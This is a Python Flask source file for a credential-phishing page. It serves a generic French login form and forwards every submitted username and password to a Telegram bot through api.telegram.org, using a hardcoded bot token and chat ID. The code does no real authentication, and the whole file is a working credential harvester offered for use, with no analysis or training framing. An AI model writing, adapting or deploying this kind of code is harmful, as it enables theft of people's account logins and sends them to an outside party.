from flask import Flask, request, render_template_string
import requests, os

BOT_TOKEN = "9124159954:AAEMVAyfj2CQ5GwgpoJq3PHOxEJRlkMA6p4"
CHAT_ID = "8455399916"

app = Flask(__name__)

PAGE = """<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connexion</title>
<style>body{font-family:system-ui,sans-serif;background:#0f1115;color:#e8e8e8;
display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#1a1d24;padding:32px;border-radius:12px;width:320px}
h1{font-size:18px;margin:0 0 20px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #2a2f3a;
border-radius:8px;background:#0f1115;color:#e8e8e8;box-sizing:border-box}
button{width:100%;padding:12px;margin-top:12px;border:0;border-radius:8px;
background:#3b82f6;color:#fff;font-weight:600}</style></head><body>
<div class="box"><h1>Connexion à votre compte</h1>
<form id="f"><input id="u" placeholder="Adresse e-mail ou identifiant">
<input id="p" type="password" placeholder="Mot de passe">
<button type="submit">Se connecter</button></form></div>
<script>
document.getElementById('f').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  await fetch('/api/login', { method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({u: u.value, p: p.value, t: Date.now()}) });
  p.value = '';
});
</script></body></html>"""

@app.route("/")
def index():
    return render_template_string(PAGE)

@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(silent=True) or {}
    if d.get("u") and d.get("p"):
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": f"🔑 {d['u']}\n{d['p']}"}, timeout=5)
    return {"ok": True}
